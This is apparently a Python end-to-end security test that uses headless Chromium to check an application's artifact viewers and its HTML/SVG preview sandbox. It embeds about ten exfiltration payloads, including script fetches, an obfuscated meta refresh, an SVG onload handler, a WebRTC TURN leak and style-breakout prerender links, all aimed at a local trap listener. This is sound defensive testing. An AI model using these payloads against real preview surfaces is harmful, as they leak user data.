"""Real headless Chromium smoke & security tests for Conclave's Unified Artifact Drawer.

Verifies live against the running Conclave stack (http://localhost:8080):
1. H1 & H2: Sandboxed HTML and SVG previews render cleanly (zero Angular NG0910 errors) AND block ALL 7
   exfiltration payloads (fetch/img, <!--<head>-->, script-before-<head>, <head-x>, window.location,
   entity-obfuscated meta refresh &#114;efresh, and SVG script/image) against a real local HTTP listener.
2. H3: Extend-HQ Rust/WASM viewers for .docx, .xlsx, and .pptx all initialize cleanly with self-hosted
   workers + WASM (zero 'import worker failed' / 'Couldn't open this deck' errors).
3. Chart, Mermaid, PDF, and CSV artifact viewers all render cleanly in the Unified Artifact Drawer.
4. Missing .js assets return 404 (not index.html) and index.html carries strict `frame-src blob:` CSP.
"""

from __future__ import annotations

import base64
import hashlib
import http.server
import io
import json
import os
import shutil
import socket
import struct
import subprocess
import tempfile
import threading
import time
import urllib.parse
import uuid
import zipfile
from pathlib import Path

import httpx
import pytest

EDGE = os.environ.get("CONCLAVE_E2E_EDGE", "http://localhost:8080")
SESSION = os.environ.get("CONCLAVE_E2E_SESSION", "http://localhost:8101")
SVC_TOKEN = os.environ.get("CONCLAVE_SERVICE_TOKEN", "dev-service-token")


def _find_chrome() -> str | None:
    candidates = [
        os.environ.get("CONCLAVE_CHROME_BIN"),
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
        shutil.which("google-chrome"),
        shutil.which("chromium"),
        shutil.which("chromium-browser"),
    ]
    pw_cache = Path.home() / "Library" / "Caches" / "ms-playwright"
    if pw_cache.is_dir():
        for p in sorted(pw_cache.glob("chromium_headless_shell-*/**/chrome-headless-shell"), reverse=True):
            candidates.append(str(p))
        for p in sorted(pw_cache.glob("chromium-*/**/Chromium"), reverse=True):
            candidates.append(str(p))
    for c in candidates:
        if c and Path(c).is_file():
            return c
    return None


def _free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _make_docx(lines: list[str]) -> bytes:
    buf = io.BytesIO()
    ps = "".join(f"<w:p><w:r><w:t>{ln}</w:t></w:r></w:p>" for ln in lines)
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "word/document.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            f"<w:body>{ps}</w:body></w:document>",
        )
    return buf.getvalue()


def _make_xlsx() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.worksheet+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/workbook.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<sheets><sheet name="Model" sheetId="1" r:id="rId1"/></sheets></workbook>',
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/worksheets/sheet1.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            '<sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>Northwind EBITDA</t></is></c><c r="B1"><v>54.2</v></c></row></sheetData>'
            "</worksheet>",
        )
    return buf.getvalue()


def _make_pptx() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>'
            '<Override PartName="/ppt/slides/slide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "ppt/presentation.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst>'
            '<p:sldSz cx="9144000" cy="6858000"/>'
            "</p:presentation>",
        )
        zf.writestr(
            "ppt/_rels/presentation.xml.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "ppt/slides/slide1.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" '
            'xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main">'
            "<p:cSld><p:spTree>"
            '<p:nvGrpSpPr><p:cNvPr id="1" name=""/><p:cNvGrpSpPr/><p:nvPr/></p:nvGrpSpPr><p:grpSpPr/>'
            '<p:sp><p:nvSpPr><p:cNvPr id="2" name="Title"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr>'
            '<p:spPr><a:xfrm><a:off x="457200" y="457200"/><a:ext cx="8229600" cy="1143000"/></a:xfrm>'
            '<a:prstGeom prst="rect"><a:avLst/></a:prstGeom></p:spPr>'
            "<p:txBody><a:bodyPr/><a:lstStyle/><a:p><a:r><a:t>Northwind Board Summary</a:t></a:r></a:p></p:txBody>"
            "</p:sp></p:spTree></p:cSld></p:sld>",
        )
    return buf.getvalue()


def _make_pdf() -> bytes:
    body = b"BT /F1 12 Tf 72 720 Td (Northwind Term Sheet) Tj ET"
    objs = [
        b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n",
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n",
        b"3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >> endobj\n",
        f"4 0 obj << /Length {len(body)} >> stream\n".encode() + body + b"\nendstream endobj\n",
        b"5 0 obj << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> endobj\n",
    ]
    out = bytearray(b"%PDF-1.4\n")
    offs = [0]
    for o in objs:
        offs.append(len(out))
        out.extend(o)
    xref = len(out)
    out.extend(f"xref\n0 {len(objs) + 1}\n0000000000 65535 f \n".encode())
    for off in offs[1:]:
        out.extend(f"{off:010d} 00000 n \n".encode())
    out.extend(f"trailer << /Size {len(objs) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode())
    return bytes(out)


class _CDP:
    """Minimal stdlib RFC6455 Chrome DevTools Protocol client (zero external dependencies)."""

    def __init__(self, ws_url: str) -> None:
        self.ws_url = ws_url
        self.sock: socket.socket | None = None
        self.seq = 0
        self.console_errors: list[str] = []
        self.exceptions: list[str] = []
        self.failed_urls: list[tuple[int, str]] = []

    def __enter__(self):
        parsed = urllib.parse.urlparse(self.ws_url)
        host = parsed.hostname or "127.0.0.1"
        port = parsed.port or 80
        path = parsed.path + (f"?{parsed.query}" if parsed.query else "")
        self.sock = socket.create_connection((host, port), timeout=15)
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        req = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n"
        )
        self.sock.sendall(req.encode("ascii"))
        hdr = b""
        while b"\r\n\r\n" not in hdr:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise RuntimeError("WebSocket handshake failed")
            hdr += chunk
        expect = base64.b64encode(
            hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()
        ).decode()
        if expect.encode() not in hdr:
            raise RuntimeError(f"Invalid WebSocket accept header: {hdr[:200]!r}")
        self._buf = bytearray(hdr.split(b"\r\n\r\n", 1)[1])
        self.call("Runtime.enable")
        self.call("Page.enable")
        self.call("Network.enable")
        return self

    def __exit__(self, *_):
        if self.sock:
            self.sock.close()

    def _recv_exact(self, n: int) -> bytes:
        assert self.sock is not None
        while len(self._buf) < n:
            chunk = self.sock.recv(65_536)
            if not chunk:
                raise RuntimeError("CDP socket closed")
            self._buf.extend(chunk)
        out = bytes(self._buf[:n])
        del self._buf[:n]
        return out

    def _send_text(self, text: str) -> None:
        assert self.sock is not None
        data = text.encode("utf-8")
        mask = os.urandom(4)
        header = bytearray([0x81])
        ln = len(data)
        if ln < 126:
            header.append(0x80 | ln)
        elif ln < 65536:
            header.append(0x80 | 126)
            header.extend(struct.pack("!H", ln))
        else:
            header.append(0x80 | 127)
            header.extend(struct.pack("!Q", ln))
        header.extend(mask)
        masked = bytes(b ^ mask[i & 3] for i, b in enumerate(data))
        self.sock.sendall(bytes(header) + masked)

    def _recv_msg(self) -> dict:
        while True:
            b1, b2 = self._recv_exact(2)
            opcode = b1 & 0x0F
            ln = b2 & 0x7F
            if ln == 126:
                ln = struct.unpack("!H", self._recv_exact(2))[0]
            elif ln == 127:
                ln = struct.unpack("!Q", self._recv_exact(8))[0]
            payload = self._recv_exact(ln)
            if opcode == 0x8:
                raise RuntimeError("CDP connection closed")
            if opcode == 0x9:
                assert self.sock is not None
                self.sock.sendall(bytes([0x8A, 0x80, 0, 0, 0, 0]))
                continue
            if opcode == 0x1:
                return json.loads(payload.decode("utf-8"))

    def call(self, method: str, params: dict | None = None) -> dict:
        self.seq += 1
        cid = self.seq
        self._send_text(json.dumps({"id": cid, "method": method, "params": params or {}}))
        while True:
            msg = self._recv_msg()
            if msg.get("id") == cid:
                if "error" in msg:
                    raise RuntimeError(f"CDP {method} failed: {msg['error']}")
                return msg.get("result", {})
            if msg.get("method") == "Runtime.exceptionThrown":
                desc = msg["params"]["exceptionDetails"].get("exception", {}).get("description") or msg[
                    "params"
                ]["exceptionDetails"].get("text", "")
                self.exceptions.append(str(desc))
            elif msg.get("method") == "Runtime.consoleAPICalled" and msg["params"].get("type") == "error":
                txt = " ".join(
                    str(a.get("value") or a.get("description") or "") for a in msg["params"].get("args", [])
                )
                self.console_errors.append(txt)
            elif msg.get("method") == "Network.responseReceived":
                resp = msg["params"].get("response", {})
                st = int(resp.get("status", 200))
                if st >= 400:
                    self.failed_urls.append((st, str(resp.get("url", ""))))

    def eval(self, expr: str):
        r = self.call("Runtime.evaluate", {"expression": expr, "awaitPromise": True, "returnByValue": True})
        if "exceptionDetails" in r:
            raise RuntimeError(f"JS eval error: {r['exceptionDetails']}")
        return r.get("result", {}).get("value")


def test_browser_artifact_viewers_and_csp_exfil_defense():
    chrome = _find_chrome()
    if not chrome:
        pytest.skip("no headless Chrome/Chromium binary found on this host")
    try:
        httpx.get(f"{EDGE}/healthz", timeout=3).raise_for_status()
    except (httpx.HTTPError, OSError):
        pytest.skip("live Conclave stack is not running on http://localhost:8080")

    for entry_path in ("/", "/index.html", "/INDEX.HTML"):
        idx_resp = httpx.get(f"{EDGE}{entry_path}", timeout=5)
        assert idx_resp.status_code == 200, entry_path
        assert "frame-src blob:" in idx_resp.headers.get("content-security-policy", ""), entry_path
    assert httpx.get(f"{EDGE}/index.html%00", timeout=5).status_code in (400, 404)
    assert httpx.get(f"{EDGE}/nonexistent-worker-9999.js", timeout=5).status_code == 404
    for worker in ("docx-import-worker.js", "native-parser-worker.js", "xlsx-worker.js"):
        wr = httpx.get(f"{EDGE}/{worker}", timeout=5)
        assert wr.status_code == 200 and "javascript" in wr.headers.get("content-type", "").lower(), worker

    exfil_hits: list[str] = []

    class _TcpLoggingHttpServer(http.server.HTTPServer):
        def get_request(self):
            conn, addr = super().get_request()
            exfil_hits.append(f"TCP:{addr[0]}:{addr[1]}")
            return conn, addr

    class _Trap(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            exfil_hits.append(f"HTTP:{self.path}")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *_):
            pass

    trap_port = _free_port()
    trap_srv = _TcpLoggingHttpServer(("127.0.0.1", trap_port), _Trap)
    trap_thread = threading.Thread(target=trap_srv.serve_forever, daemon=True)
    trap_thread.start()

    udp_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    udp_sock.bind(("127.0.0.1", 0))
    udp_port = udp_sock.getsockname()[1]
    udp_sock.settimeout(0.2)
    stop_traps = threading.Event()

    def _udp_watch():
        while not stop_traps.is_set():
            try:
                data, _addr = udp_sock.recvfrom(4096)
                if data:
                    exfil_hits.append(f"UDP:{data[:80]!r}")
            except TimeoutError:
                continue
            except OSError:
                break

    udp_thread = threading.Thread(target=_udp_watch, daemon=True)
    udp_thread.start()

    ana = httpx.Client(base_url=EDGE, headers={"X-Conclave-User": "ana"}, timeout=30)
    core = httpx.Client(
        base_url=SESSION,
        headers={"Authorization": f"Bearer {SVC_TOKEN}", "X-Conclave-Service": "agents"},
        timeout=30,
    )
    room_name = f"Browser Smoke {uuid.uuid4().hex[:6]}"
    sp = ana.post("/api/spaces", json={"name": room_name, "members": ["ben"]}).json()["space_id"]
    task_id = core.post(
        "/v1/tasks", json={"space_id": sp, "requested_by": "ana", "agent_role": "lead"}
    ).json()["task_id"]

    trap = f"http://127.0.0.1:{trap_port}"
    artifacts_to_check: list[tuple[str, str]] = []

    def _create_inline(mode: str, title: str, content: str):
        r = core.post(
            f"/v1/tasks/{task_id}/artifacts",
            json={"render_mode": mode, "title": title, "content": content},
        )
        assert r.status_code == 201, r.text
        artifacts_to_check.append((mode, title))

    _create_inline(
        "chart",
        "Smoke Chart",
        json.dumps(
            {
                "type": "waterfall",
                "title": "Smoke Chart",
                "xKey": "stage",
                "series": [{"key": "val", "label": "Leverage"}],
                "data": [{"stage": "Open", "val": 3.5}, {"stage": "Close", "val": 4.2, "isTotal": True}],
            }
        ),
    )
    _create_inline("mermaid", "Smoke Mermaid", "flowchart LR\n  A[Start] --> B[Verify] --> C[Done]")
    _create_inline("html", "Smoke HTML Clean", "<h1>Hello Sandboxed HTML</h1><p>Rendered safely.</p>")
    _create_inline(
        "svg",
        "Smoke SVG Clean",
        '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><rect width="120" height="40" fill="#2563eb"/><text x="10" y="25" fill="#fff">SVG OK</text></svg>',
    )
    _create_inline(
        "html", "Exfil 1 Fetch", f"<img src='{trap}/img1'><script>fetch('{trap}/fetch1')</script><p>e1</p>"
    )
    _create_inline(
        "html",
        "Exfil 2 CommentHead",
        f"<!--<head>--><script>fetch('{trap}/c2')</script><head></head><p>e2</p>",
    )
    _create_inline("html", "Exfil 3 PreHead", f"<script>fetch('{trap}/p3')</script><head></head><p>e3</p>")
    _create_inline("html", "Exfil 4 HeadX", f"<head-x><script>fetch('{trap}/hx4')</script></head-x><p>e4</p>")
    _create_inline(
        "html", "Exfil 5 Location", f"<script>window.location='{trap}/loc5?d=SECRET'</script><p>e5</p>"
    )
    _create_inline(
        "html", "Exfil 6 MetaRefresh", f'<meta http-equiv="&#114;efresh" content="0;url={trap}/m6"><p>e6</p>'
    )
    _create_inline(
        "svg",
        "Exfil 7 SvgScript",
        f'<svg xmlns="http://www.w3.org/2000/svg" onload="fetch(\'{trap}/s7\')"><script>fetch(\'{trap}/s7b\')</script><link rel="preconnect" href="{trap}"/><image href="{trap}/s7i"/></svg>',
    )
    _create_inline(
        "html",
        "Exfil 8 WebRTC+Preconnect",
        f'<link rel="preconnect" href="{trap}"><link rel="dns-prefetch" href="//leak.invalid">'
        f"<script>var pc=new RTCPeerConnection({{iceServers:[{{urls:'turn:127.0.0.1:{udp_port}',username:'FALCON-SECRET',credential:'x'}}]}});pc.createDataChannel('x');pc.createOffer().then(o=>pc.setLocalDescription(o));</script><p>e8</p>",
    )
    _create_inline(
        "html",
        "Exfil 9 StyleBreakout",
        f'<style><@import x;/style><link rel=prerender href="{trap}/style9?d=SECRET"></style><p>e9</p>',
    )
    _create_inline(
        "svg",
        "Exfil 10 SvgCdataStyle",
        f'<svg xmlns="http://www.w3.org/2000/svg"><style><![CDATA[</style><link rel=prerender href="{trap}/svg10?d=SECRET">]]></style><rect width="10" height="10"/></svg>',
    )

    for fname, raw, ctype, mode in [
        (
            "Smoke_Doc.docx",
            _make_docx(["Northwind Credit Memo", "Leverage 4.1x"]),
            "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            "docx",
        ),
        (
            "Smoke_Model.xlsx",
            _make_xlsx(),
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
            "xlsx",
        ),
        (
            "Smoke_Deck.pptx",
            _make_pptx(),
            "application/vnd.openxmlformats-officedocument.presentationml.presentation",
            "pptx",
        ),
        ("Smoke_Sheet.pdf", _make_pdf(), "application/pdf", "pdf"),
        ("Smoke_Comps.csv", b"Issuer,Leverage\nNorthwind,4.1x\n", "text/csv", "csv"),
    ]:
        up = ana.post(
            f"/api/spaces/{sp}/files", files={"file": (fname, raw, ctype)}, data={"post_message": "false"}
        )
        assert up.status_code == 201, up.text
        artifacts_to_check.append((mode, fname))

    cdp_port = _free_port()
    user_dir = tempfile.mkdtemp(prefix="conclave-chrome-")
    proc = subprocess.Popen(
        [
            chrome,
            "--headless=new",
            "--disable-gpu",
            "--no-sandbox",
            f"--remote-debugging-port={cdp_port}",
            f"--user-data-dir={user_dir}",
            "about:blank",
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        ws_url = None
        for _ in range(50):
            try:
                tabs = httpx.get(f"http://127.0.0.1:{cdp_port}/json/list", timeout=1).json()
                page_tab = next(
                    (t for t in tabs if t.get("type") == "page" and t.get("webSocketDebuggerUrl")), None
                )
                if page_tab:
                    ws_url = page_tab["webSocketDebuggerUrl"]
                    break
            except (httpx.HTTPError, OSError, ValueError):
                time.sleep(0.1)
                continue
            time.sleep(0.1)
        assert ws_url, "Chrome CDP did not become ready"

        with _CDP(ws_url) as cdp:
            cdp.call(
                "Emulation.setDeviceMetricsOverride",
                {"width": 1440, "height": 900, "deviceScaleFactor": 1, "mobile": False},
            )
            cdp.call("Page.navigate", {"url": f"{EDGE}/index.html"})
            time.sleep(1.0)
            cdp.eval("localStorage.setItem('conclave.user', 'ana'); location.reload();")
            found = False
            for _ in range(40):
                found = bool(
                    cdp.eval(
                        f"(() => {{ const btn = [...document.querySelectorAll('nav button')].find(b => b.textContent.includes({json.dumps(room_name)})); if (btn) {{ btn.click(); return true; }} return false; }})()"
                    )
                )
                if found:
                    break
                time.sleep(0.25)
            assert found, f"could not find room '{room_name}' in sidebar"
            for _ in range(30):
                cnt = cdp.eval(
                    "document.querySelectorAll('[data-testid=\"conclave-aside\"] .art-mini-tag').length"
                )
                if cnt and cnt >= len(artifacts_to_check):
                    break
                time.sleep(0.25)

            cdp.failed_urls.clear()

            check_sequence = [*artifacts_to_check, ("docx", "Smoke_Doc.docx")]
            width_checked = False
            for mode, label in check_sequence:
                clicked = cdp.eval(
                    f"(() => {{ const b = [...document.querySelectorAll('[data-testid=\"conclave-aside\"] button.link-btn')].find(x => x.textContent.includes({json.dumps(label)})); if (b) {{ b.click(); return true; }} return false; }})()"
                )
                assert clicked, f"could not click artifact {label} ({mode}) in sidebar"
                for _ in range(30):
                    if cdp.eval(
                        'Boolean(document.querySelector(\'aside.artifact-drawer button[aria-label="Expand split pane"], aside.artifact-drawer button[aria-label="Compact width"]\'))'
                    ):
                        break
                    time.sleep(0.1)
                wait_s = 3.0 if mode in ("docx", "xlsx", "pptx") else 0.7
                time.sleep(wait_s)
                state = cdp.eval(
                    """(() => {
                      const drawer = document.querySelector('aside.artifact-drawer');
                      if (!drawer) return { open: false };
                      const rect = drawer.getBoundingClientRect();
                      const txt = drawer.innerText || '';
                      const iframe = drawer.querySelector('iframe.sandbox-iframe');
                      const pdfPage = drawer.querySelector('.pdf-page canvas');
                      const svg = drawer.querySelector('[data-testid="conclave-chart"] svg, [data-testid="conclave-mermaid"] svg');
                      const tbl = drawer.querySelector('table.md-table');
                      const officeCanvas = drawer.querySelector('.office-canvas');
                      const officeHtmlLen = officeCanvas ? officeCanvas.innerHTML.length : 0;
                      return {
                        open: true,
                        width: rect.width,
                        txt: txt.slice(0, 600),
                        hasIframe: Boolean(iframe),
                        sandboxAttr: iframe ? iframe.getAttribute('sandbox') : null,
                        hasPdf: Boolean(pdfPage && pdfPage.width > 100),
                        hasSvg: Boolean(svg),
                        hasTable: Boolean(tbl),
                        officeHtmlLen,
                      };
                    })()"""
                )
                assert state and state.get("open"), f"drawer did not open for {label}"
                txt = state["txt"]
                assert "NG0910" not in txt, f"NG0910 error on {label}"
                assert "Could not initialize" not in txt, f"init failure on {label}: {txt}"
                assert "setWasmSource" not in txt, f"HIGH 3 DOCX reopen error on {label}: {txt}"
                assert "import worker failed" not in txt.lower(), f"DOCX worker failure on {label}: {txt}"
                assert "couldn't open this deck" not in txt.lower(), f"PPTX worker failure on {label}: {txt}"
                if not width_checked:
                    assert state["width"] >= 520, f"M8 drawer stuck narrow: {state['width']}"
                    cdp.eval(
                        "document.querySelector('aside.artifact-drawer button[aria-label=\"Expand split pane\"]')?.click()"
                    )
                    time.sleep(0.2)
                    exp_w = cdp.eval(
                        "document.querySelector('aside.artifact-drawer')?.getBoundingClientRect().width || 0"
                    )
                    assert exp_w >= 750, f"M8 expand did not widen drawer: {exp_w}"
                    cdp.eval(
                        "document.querySelector('aside.artifact-drawer button[aria-label=\"Compact width\"]')?.click()"
                    )
                    time.sleep(0.1)
                    width_checked = True
                if mode in ("chart", "mermaid"):
                    assert state["hasSvg"], f"expected rendered SVG for {label}"
                elif mode in ("html", "svg"):
                    assert state["hasIframe"] and state["sandboxAttr"] in ("", "allow-scripts"), state
                elif mode == "pdf":
                    assert state["hasPdf"], f"expected blob: PDF iframe for {label}"
                elif mode == "csv":
                    assert state["hasTable"], f"expected sortable CSV table for {label}"
                elif mode in ("docx", "xlsx", "pptx"):
                    assert state["officeHtmlLen"] > 40, (
                        f"expected rendered Extend-HQ {mode} DOM for {label}: {state}"
                    )
                    if mode == "docx":
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Enable live editing')); b?.click(); })()"
                        )
                        time.sleep(0.35)
                        after_edit_txt = cdp.eval(
                            "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                        )
                        assert "Unsaved edits" not in after_edit_txt, (
                            f"M7 false dirty state on DOCX: {after_edit_txt}"
                        )
                        focused = cdp.eval(
                            """(() => {
                              const root = document.querySelector('aside.artifact-drawer .office-canvas');
                              if (!root) return { err: 'no .office-canvas' };
                              const findTarget = (container) => {
                                const tw = document.createTreeWalker(container, NodeFilter.SHOW_TEXT);
                                let node;
                                while ((node = tw.nextNode())) {
                                  if (node.textContent && node.textContent.includes('Northwind')) {
                                    const rng = document.createRange();
                                    rng.selectNodeContents(node);
                                    const r = rng.getBoundingClientRect();
                                    if (r.width > 0 && r.height > 0) return { x: Math.round(r.left + 8), y: Math.round(r.top + r.height / 2) };
                                  }
                                }
                                for (const el of container.querySelectorAll('*')) {
                                  if (el.shadowRoot) {
                                    const hit = findTarget(el.shadowRoot);
                                    if (hit) return hit;
                                  }
                                }
                                return null;
                              };
                              const hit = findTarget(root);
                              if (hit) return hit;
                              const r = root.getBoundingClientRect();
                              return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + 140), fallback: root.innerHTML.slice(0, 300) };
                            })()"""
                        )
                        assert isinstance(focused, dict) and "x" in focused, (
                            f"expected editable DOCX surface inside .office-canvas: {focused}"
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mousePressed",
                                "x": focused["x"],
                                "y": focused["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mouseReleased",
                                "x": focused["x"],
                                "y": focused["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        time.sleep(0.2)
                        cdp.call(
                            "Input.dispatchKeyEvent",
                            {"type": "keyDown", "key": "a", "code": "KeyA", "text": "a"},
                        )
                        cdp.call("Input.dispatchKeyEvent", {"type": "keyUp", "key": "a", "code": "KeyA"})
                        time.sleep(0.45)
                        typed_txt = cdp.eval(
                            "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                        )
                        assert "Unsaved edits" in typed_txt, (
                            f"HIGH-2: real DOCX typing did not mark dirty (click={focused}): {typed_txt}"
                        )
                    elif mode == "xlsx":
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Enable live editing')); b?.click(); })()"
                        )
                        time.sleep(2.0)
                        assert "Unsaved edits" not in (
                            cdp.eval("document.querySelector('aside.artifact-drawer')?.innerText || ''")
                        ), "XLSX false dirty on enable"
                        cell_pt = cdp.eval(
                            """(() => {
                              const box = document.querySelector('aside.artifact-drawer .office-canvas');
                              if (!box) return null;
                              const r = box.getBoundingClientRect();
                              return {
                                x: Math.round(r.left + 150),
                                y: Math.round(Math.max(r.top, 200) + 200),
                                rect: { top: Math.round(r.top), h: Math.round(r.height), w: Math.round(r.width) },
                              };
                            })()"""
                        )
                        assert isinstance(cell_pt, dict), (
                            f"expected XLSX canvas inside .office-canvas: {cell_pt}"
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mousePressed",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mouseReleased",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 1,
                            },
                        )
                        time.sleep(0.1)
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mousePressed",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 2,
                            },
                        )
                        cdp.call(
                            "Input.dispatchMouseEvent",
                            {
                                "type": "mouseReleased",
                                "x": cell_pt["x"],
                                "y": cell_pt["y"],
                                "button": "left",
                                "clickCount": 2,
                            },
                        )
                        time.sleep(0.25)
                        cdp.call("Input.insertText", {"text": "777"})
                        time.sleep(0.1)
                        cdp.call(
                            "Input.dispatchKeyEvent",
                            {"type": "keyDown", "key": "Enter", "code": "Enter", "windowsVirtualKeyCode": 13},
                        )
                        cdp.call(
                            "Input.dispatchKeyEvent",
                            {"type": "keyUp", "key": "Enter", "code": "Enter", "windowsVirtualKeyCode": 13},
                        )
                        time.sleep(0.6)
                        xl_dirty = cdp.eval(
                            "document.querySelector('aside.artifact-drawer')?.innerText || ''"
                        )
                        assert "Unsaved edits" in xl_dirty, (
                            f"XLSX cell edit did not mark dirty (pt={cell_pt}): {xl_dirty}"
                        )
                        cdp.eval(
                            "(() => { const b = [...document.querySelectorAll('aside.artifact-drawer button')].find(x => x.textContent.includes('Editing enabled')); b?.click(); })()"
                        )
                        time.sleep(0.3)
                        assert cdp.eval(
                            "Boolean(document.querySelector('[data-testid=\"conclave-confirm\"]'))"
                        ), "Blocker 3: turning off XLSX editing did not ask!"
                        cdp.eval(
